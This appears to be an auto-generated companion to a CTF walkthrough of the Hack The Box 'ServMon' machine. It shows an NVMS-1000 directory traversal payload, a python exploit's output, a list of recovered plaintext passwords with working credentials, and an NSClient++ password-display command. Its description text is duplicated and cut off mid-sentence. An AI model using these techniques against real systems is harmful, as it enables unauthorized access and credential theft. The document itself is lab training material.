# Walkthrough

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-23C9AE4E0321EF7A`
> Repository: jesusgavancho/ctf11
> Original path: Hackthebox/Soluciones/Machines/Easy/ServMon/Walkthrough.md
> Source: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Easy/ServMon/Walkthrough.md
> License: MIT
> Validation: unverified
> Verification: imported
> Category: miscellaneous

**Category:** `miscellaneous`
**Subcategory:** `general`
**Platform:** CTF 11
**Difficulty:** 

## Description

1, Recon port scan 21/tcp ftp 22/tcp ssh 80/tcp http 135/tcp RPC 445/tcp SMB 8443/tcp https-alt page check We can get the name of page title NVMS-1000 And we can also get the exploits of that NVMS 1000 - Directory Traversal Let's try to check other useful files and creds. But I did not know which files I need to check. Let's come to port 21(service ftp). Very luckily, we can login with anonymous user. Then we know to get the Password.txt from Nathan's Desktop and we also know Nadine did not upload the password. That means the password would be not changed. Let's get the Password.txt, then the payload is /../../../../../../../../../../../../users/nathan/desktop/passwords.txt Let's use the crackmapexec to check the SMB credit. ServMon\nadine:L1k3B1gBut7s@W0rk 2, shell as nadine By check the credit to evil-winrm and smbclient and ssh. Only ssh could be useful for us and we can get shell of

## Concept

1, Recon port scan 21/tcp ftp 22/tcp ssh 80/tcp http 135/tcp RPC 445/tcp SMB 8443/tcp https-alt page check We can get the name of page title NVMS-1000 And we can also get the exploits of that NVMS 1000 - Directory Traversal Let's try to check other useful files and creds. But I did not know which files I need to check. Let's come to port 21(service ftp). Very luckily, we can login with anonymous user. Then we know to get the Password.txt from Nathan's Desktop and we also know Nadine did not upload the password. That means the password would be not changed. Let's get the Password.txt, then the payload is /../../../../../../../../../../../../users/nathan/desktop/passwords.txt Let's use the crackmapexec to check the SMB credit. ServMon\nadine:L1k3B1gBut7s@W0rk 2, shell as nadine By check the credit to evil-winrm and smbclient and ssh. Only ssh could be useful for us and we can get shell of

## Objective

Reproduce the documented solution for Walkthrough and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2
- Documented command 3
- Documented command 4

## Tools

wget, netcat, python, file, smbclient, crackmapexec, evil-winrm

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

```bash
python3 nvms.py {target_ip} Windows/system.ini win.ini
[+] DT Attack Succeeded
[+] Saving File Content
[+] Saved
[+] File Content

++++++++++ BEGIN ++++++++++
; for 16-bit app support
[386Enh]
woafont=dosapp.fon
EGA80WOA.FON=EGA80WOA.FON
EGA40WOA.FON=EGA40WOA.FON
CGA80WOA.FON=CGA80WOA.FON
CGA40WOA.FON=CGA40WOA.FON

[drivers]
wave=mmdrv.dll
timer=timer.drv

[mci]

++++++++++  END  ++++++++++
```

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

```bash
cat Confidential.txt
Nathan,

I left your Passwords.txt file on your Desktop.  Please remove this once you have edited it yourself and place it back into the secure folder.

Regards

Nadine

cat 'Notes to do.txt'
1) Change the password for NVMS - Complete
2) Lock down the NSClient Access - Complete
3) Upload the passwords
4) Remove public access to NVMS
5) Place the secret files in SharePoint
```

### exploitation: Documented command 3

Run the documented command 3 and inspect its output.

Documented artifact:
Password.txt

1nsp3ctTh3Way2Mars!
Th3r34r3To0M4nyTrait0r5!
B3WithM30r4ga1n5tMe
L1k3B1gBut7s@W0rk
0nly7h3y0unGWi11F0l10w
IfH3s4b0Utg0t0H1sH0me
Gr4etN3w5w17hMySk1Pa5$

### exploitation: Documented command 4

Run the documented command 4 and inspect its output.

Documented artifact:
user.txt

administrator
nathan
nadine

### exploitation: Documented command 5

Run the documented command 5 and inspect its output.

Documented artifact:
nadine@SERVMON C:\Program Files\NSClient++>nscp web -- password --display
Current password: <REDACTED_SECRET>

### exploitation: Documented command 6

Run the documented command 6 and inspect its output.

Documented artifact:
; Undocumented key                                                                                  
allowed hosts = 127.0.0.1

## Source

- Repository: `jesusgavancho/ctf11`
- Path: `Hackthebox/Soluciones/Machines/Easy/ServMon/Walkthrough.md`
- Commit: `01e0979f6ff8b9a2c2e1c1184691caa743fb06ba`
- URL: https://github.com/jesusgavancho/ctf11/blob/01e0979f6ff8b9a2c2e1c1184691caa743fb06ba/Hackthebox/Soluciones/Machines/Easy/ServMon/Walkthrough.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
